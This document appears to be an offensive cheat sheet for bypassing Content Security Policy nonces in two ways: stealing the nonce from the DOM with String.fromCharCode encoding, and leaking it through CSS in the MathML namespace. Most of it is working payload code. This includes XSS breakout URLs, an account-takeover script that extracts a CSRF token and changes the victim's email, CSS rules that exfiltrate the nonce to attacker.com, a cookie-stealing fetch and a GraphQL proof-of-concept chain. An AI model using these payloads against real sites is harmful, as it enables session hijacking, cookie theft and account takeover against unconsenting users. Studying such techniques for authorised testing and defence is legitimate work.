# CSP Nonce Bypass Techniques

## Overview

Two nonce bypass families:

1. **DOM-Based Nonce Theft**: XSS executes inside nonce-protected script → reads nonce via `element.nonce` IDL → stamps onto new `<script>`. Blocked chars bypassed via `String.fromCharCode()`.
2. **MathML Namespace Nonce Leak via CSS**: Browsers hide `nonce` from CSS selectors in HTML namespace. Elements inside `<math>` (MathML namespace) exempt. Inject dangling `<math>` before nonce-protected `<script>` → nonce visible to CSS → exfil char-by-char.

**Severity**: P2 — stored/reflected XSS w/ CSP bypass → CSRF token extraction, session hijacking, ATO.

---

## Indicators of Vulnerability

- `Content-Security-Policy: script-src 'nonce-...'` (nonce-based, no `'unsafe-inline'`)
- URL/param values interpolated into JS string literals inside nonce-protected `<script>`
- Single quotes not filtered at injection (allows JS string breakout)
- HTML injection before nonce-protected `<script>` + permissive `style-src` (MathML variant)
- `document.querySelector('script[nonce]')?.getAttribute('nonce')` returns `""` in console

---

## Variant 1: DOM-Based Nonce Theft (element.nonce + String.fromCharCode)

**Key insight**: `element.nonce` (IDL) returns real nonce even when `getAttribute('nonce')` returns empty.

**Char filter bypass**: Sink blocks `{}<>"[]` + whitespace → use `String.fromCharCode()` encoding.

**Redirect cancellation**: `location.href='foo://a'` overrides redirect w/o cancelling pending fetch/XHR.

**Steps**:
1. Break out of string literal (unfiltered single quote)
2. Cancel redirect: `location.href='foo://a'`
3. Create script: `s=document.createElement('script')`
4. Steal nonce: `s.nonce=document.getElementsByTagName('script').item(1).nonce`
5. Set payload: `s.innerText=String.fromCharCode(N)+...`
6. Append: `document.head.appendChild(s)`

### Example Payloads

#### Step 1: XSS Confirmation

```javascript
// Rendered as: <script nonce="NONCE">window.location.href = 'INJECTION?params...'</script>
https://target.example.com/';alert(document.domain);//
```

#### Step 2: Full CSP Nonce Bypass Payload

```
https://target.example.com/';location.href='foo://a';s=document.createElement('script');s.nonce=document.getElementsByTagName('script').item(1).nonce;s.innerText=String.fromCharCode(102)+String.fromCharCode(101)+...;document.head.appendChild(s);//
```

#### Step 3: Generating String.fromCharCode Encoding

```bash
cat payload.js | xxd -ps -c 0 | sed -e 's/\(..\)/\1\n/g' | \
  while read i; do echo -n "String.fromCharCode($((16#${i})))+"; done
```

#### Step 4: ATO Payload (decoded)

```javascript
fetch("https://target.example.com/url/to/get/csrf/")
  .then(r => r.text())
  .then(r => {
    csrf_token = /data-token="([^"]*)"/.exec(r)[1];
    var xhr = new XMLHttpRequest();
    xhr.open("POST", "https://target.example.com/api/to/change/email", true);
    xhr.setRequestHeader("X-Csrf-Token", csrf_token);
    xhr.setRequestHeader("Content-Type", "application/json");
    xhr.withCredentials = true;
    xhr.send(JSON.stringify({email: 'attacker@evil.com'}));
  });
```

### Reconnaissance

```bash
curl -sI https://target.example.com/ | grep -i "content-security-policy"
# Look for: script-src 'nonce-...'

# Verify nonce IDL access (browser console on target):
document.getElementsByTagName('script')[1].nonce
# → should return actual nonce string

# Map character restrictions at injection sink:
# Blocked (typical): { } < > " [ ] whitespace
# Allowed (typical): ( ) = . ; / \ '
```

---

## Variant 2: MathML Namespace Nonce Leak via CSS Selectors

**Bypass**: Elements inside `<math>` parsed in MathML namespace. Nonce hiding not applied.

**Two-step chain**:
1. Inject `<style>@import 'attacker CSS'</style><math>` via server-side HTML injection
2. Attacker CSS uses `attr(nonce)` or char-by-char selectors → outbound requests carrying nonce
3. With leaked nonce, inject `<script nonce="LEAKED">payload</script>`

**Prerequisites**:
- Server-side HTML injection before nonce-protected `<script>`
- `style-src` permits `'unsafe-inline'` or attacker-controllable CSS URL

### Example Payloads

#### Injection Payload

```html
<style>
  @import 'https://attacker.com/poc.css?body=*[nonce]+%7B%0D%0A++background%3A+image-set%28attr%28nonce%29%29%3B%0D%0A%7D';
</style>
<math>
<!-- <math> open; next <script nonce="..."> parsed as MathML child → nonce visible to CSS -->
```

#### CSS Exfil via attr() (single request)

```css
*[nonce] {
  background: image-set(attr(nonce));
}
/* Browser requests: GET https://attacker.com/SECRETNONCE */
```

#### CSS Exfil via Attribute Selectors (char-by-char)

```css
*[nonce^="a"] { background: url('https://attacker.com/leak?pos=0&n=a'); }
*[nonce^="b"] { background: url('https://attacker.com/leak?pos=0&n=b'); }
/* ... continue for all chars ... */
*[nonce^="aa"] { background: url('https://attacker.com/leak?pos=1&n=aa'); }
```

#### Step 2: Using Leaked Nonce

```html
<script nonce="SECRETNONCE">
  fetch('https://attacker.com/exfil?c='+document.cookie);
</script>
```

---

## Validation

```javascript
// Variant 1: verify DOM nonce access
document.getElementsByTagName('script').item(1).nonce
// → actual nonce string

// Variant 2: verify MathML bypass
document.querySelector('math script[nonce]')?.getAttribute('nonce')
// → actual nonce string (non-empty, unlike HTML namespace)
```

**EXPLOIT (Variant 1):**
```javascript
s = document.createElement('script');
s.nonce = document.getElementsByTagName('script').item(1).nonce;
s.innerText = 'alert("CSP bypassed: " + document.domain)';
document.head.appendChild(s);
```

**POC — Full ATO Chain (Variant 1):**
```
POST /graphql HTTP/1.1
{"query": "mutation { updateReturnUrl(url: \"https://target.example.com/';location.href='foo://a';s=document.createElement('script');s.nonce=document.getElementsByTagName('script').item(1).nonce;s.innerText=String.fromCharCode(102)+...;document.head.appendChild(s);//\") { success } }"}
```

---

## Key Takeaways

- Nonces in nonce-protected `<script>` context accessible via `element.nonce` IDL → cloneable onto new scripts → policy defeated.
- `String.fromCharCode()` = universal char-filter bypass for `{}<>"[]` + whitespace.
- Namespace boundaries = consistent bypass source: MathML/SVG escape HTML namespace protections.
- `location.href='foo://a'` preferable to `window.stop()` for redirect cancellation: overrides nav w/o killing async.
